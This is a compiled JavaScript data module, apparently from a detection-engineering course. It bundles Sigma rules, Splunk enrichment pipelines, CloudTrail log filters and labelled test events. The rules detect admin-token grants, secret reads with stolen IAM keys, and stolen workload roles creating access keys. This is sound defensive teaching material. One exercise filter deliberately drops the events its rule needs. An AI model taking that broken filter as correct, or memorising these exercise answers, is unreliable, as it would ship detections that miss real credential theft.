        service: backstage_audit
`,target:`splunk`}],filters:[],targets:[`splunk`],events:`[
  {"_expect": true, "_note": "alice gives bob an admin token", "action": "api_token.create", "actor": "alice@contoso.com", "target_user": "bob@contoso.com", "scopes": "admin:write", "result": "success"},
  {"_expect": true, "_note": "Helpdesk issues an admin token for a service account", "action": "api_token.create", "actor": "helpdesk-07@contoso.com", "target_user": "svc-billing@contoso.com", "scopes": "admin:read billing:write", "result": "success"},
  {"_expect": false, "_note": "alice creates an admin token for herself", "action": "api_token.create", "actor": "alice@contoso.com", "target_user": "alice@contoso.com", "scopes": "admin:write", "result": "success"},
  {"_expect": false, "_note": "carol gets a read-only reporting token", "action": "api_token.create", "actor": "alice@contoso.com", "target_user": "carol@contoso.com", "scopes": "reports:read", "result": "success"},
  {"_expect": false, "_note": "The portal refuses the token", "action": "api_token.create", "actor": "dave@contoso.com", "target_user": "erin@contoso.com", "scopes": "admin:write", "result": "denied"}
]
`}],"coverage/log-costs":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`a-filter-that-breaks-a-rule`,text:`A filter that breaks a rule`},title:`IAM user reads a secret`,rule:`title: IAM user reads a secret
id: b1d7f0a4-3c52-4e8b-9a61-7f2e5c0d8b93
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: secretsmanager.amazonaws.com
    eventName: GetSecretValue
    userIdentity.type: IAMUser
  condition: selection
level: medium
`,pipelines:[],filters:[`title: CloudTrail events dropped before the SIEM
logsource:
  product: aws
  service: cloudtrail
filter:
  rules:
    - b1d7f0a4-3c52-4e8b-9a61-7f2e5c0d8b93 # IAM user reads a secret
  selection:
    readOnly: true
  condition: not selection
`],targets:[`splunk`,`esql`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A stolen access key reads a database password", "eventSource": "secretsmanager.amazonaws.com", "eventName": "GetSecretValue", "readOnly": true, "userIdentity": {"type": "IAMUser", "userName": "deploy-bot"}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": false, "_note": "KMS decrypts the secret for the same call", "eventSource": "kms.amazonaws.com", "eventName": "Decrypt", "readOnly": true, "userIdentity": {"type": "IAMUser", "userName": "deploy-bot"}, "sourceIPAddress": "secretsmanager.amazonaws.com"},
  {"_expect": false, "_note": "A web service reads its own password through its role", "eventSource": "secretsmanager.amazonaws.com", "eventName": "GetSecretValue", "readOnly": true, "userIdentity": {"type": "AssumedRole"}, "sourceIPAddress": "198.51.100.20"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`dropping-by-name`,text:`Dropping by name`},title:`IAM user reads a secret`,rule:`title: IAM user reads a secret
id: b1d7f0a4-3c52-4e8b-9a61-7f2e5c0d8b93
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: secretsmanager.amazonaws.com
    eventName: GetSecretValue
    userIdentity.type: IAMUser
  condition: selection
level: medium
`,pipelines:[],filters:[`title: CloudTrail events dropped before the SIEM
logsource:
  product: aws
  service: cloudtrail
filter:
  rules:
    - b1d7f0a4-3c52-4e8b-9a61-7f2e5c0d8b93 # IAM user reads a secret
  selection:
    eventSource: kms.amazonaws.com
    eventName:
      - Encrypt
      - Decrypt
      - GenerateDataKey
  condition: not selection
`],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A stolen access key reads a database password", "eventSource": "secretsmanager.amazonaws.com", "eventName": "GetSecretValue", "readOnly": true, "userIdentity": {"type": "IAMUser", "userName": "deploy-bot"}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": false, "_note": "KMS decrypts the secret for the same call", "eventSource": "kms.amazonaws.com", "eventName": "Decrypt", "readOnly": true, "userIdentity": {"type": "IAMUser", "userName": "deploy-bot"}, "sourceIPAddress": "secretsmanager.amazonaws.com"},
  {"_expect": false, "_note": "A web service reads its own password through its role", "eventSource": "secretsmanager.amazonaws.com", "eventName": "GetSecretValue", "readOnly": true, "userIdentity": {"type": "AssumedRole"}, "sourceIPAddress": "198.51.100.20"}
]
`}],enrichment:[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`people-and-workloads-in-cloudtrail`,text:`People and workloads in CloudTrail`},title:`Workload role creates a long-term credential`,rule:`title: Workload role creates a long-term credential
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: iam.amazonaws.com
    eventName:
      - CreateAccessKey
      - CreateLoginProfile
    userIdentity.type: AssumedRole
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker uses the web service's stolen role to create a key", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/i-0abc12345", "sessionContext": {"sessionIssuer": {"type": "Role", "arn": "arn:aws:iam::111122223333:role/orders-api", "userName": "orders-api"}}}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": false, "_note": "An engineer signed in through IAM Identity Center rotates a key", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/AWSReservedSSO_Admin_0123456789abcdef/alice@example.com", "sessionContext": {"sessionIssuer": {"type": "Role", "arn": "arn:aws:iam::111122223333:role/aws-reserved/sso.amazonaws.com/AWSReservedSSO_Admin_0123456789abcdef", "userName": "AWSReservedSSO_Admin_0123456789abcdef"}}}, "sourceIPAddress": "198.51.100.20"},
  {"_expect": true, "_note": "An attacker names a new role after an Identity Center one", "eventSource": "iam.amazonaws.com", "eventName": "CreateLoginProfile", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/AWSReservedSSO_Admin_backup/session", "sessionContext": {"sessionIssuer": {"type": "Role", "arn": "arn:aws:iam::111122223333:role/AWSReservedSSO_Admin_backup", "userName": "AWSReservedSSO_Admin_backup"}}}, "sourceIPAddress": "203.0.113.45"}
]
`},{tutorial:!1,exercise:!1,asks:!0,defaulted:!0,fails:[],section:{id:`people-and-workloads-in-cloudtrail`,text:`People and workloads in CloudTrail`},title:`Workload role creates a long-term credential`,rule:`title: Workload role creates a long-term credential
id: 0f4b7a92-6d3e-4c18-a5b7-92e1c0d8f364
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: iam.amazonaws.com
    eventName:
      - CreateAccessKey
      - CreateLoginProfile
    userIdentity.type: AssumedRole
  filter_main_people:
    userIdentity.sessionContext.sessionIssuer.arn|contains: ':role/aws-reserved/sso.amazonaws.com/'
  condition: selection and not filter_main_people
level: high
`,pipelines:[{yaml:`name: Role owner and environment
priority: 100
postprocessing:
  - id: role_context
    type: template
    template: |-
      {{ query }}
      | lookup aws_roles role_arn AS userIdentity.sessionContext.sessionIssuer.arn OUTPUT owner environment
      | eval owner=coalesce(owner, "unlisted"), environment=coalesce(environment, "unlisted")
`,target:`splunk`}],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker uses the web service's stolen role to create a key", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/i-0abc12345", "sessionContext": {"sessionIssuer": {"type": "Role", "arn": "arn:aws:iam::111122223333:role/orders-api", "userName": "orders-api"}}}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": false, "_note": "An engineer signed in through IAM Identity Center rotates a key", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/AWSReservedSSO_Admin_0123456789abcdef/alice@example.com", "sessionContext": {"sessionIssuer": {"type": "Role", "arn": "arn:aws:iam::111122223333:role/aws-reserved/sso.amazonaws.com/AWSReservedSSO_Admin_0123456789abcdef", "userName": "AWSReservedSSO_Admin_0123456789abcdef"}}}, "sourceIPAddress": "198.51.100.20"},
  {"_expect": true, "_note": "An attacker names a new role after an Identity Center one", "eventSource": "iam.amazonaws.com", "eventName": "CreateLoginProfile", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/AWSReservedSSO_Admin_backup/session", "sessionContext": {"sessionIssuer": {"type": "Role", "arn": "arn:aws:iam::111122223333:role/AWSReservedSSO_Admin_backup", "userName": "AWSReservedSSO_Admin_backup"}}}, "sourceIPAddress": "203.0.113.45"}
]
`}]};export{e as default};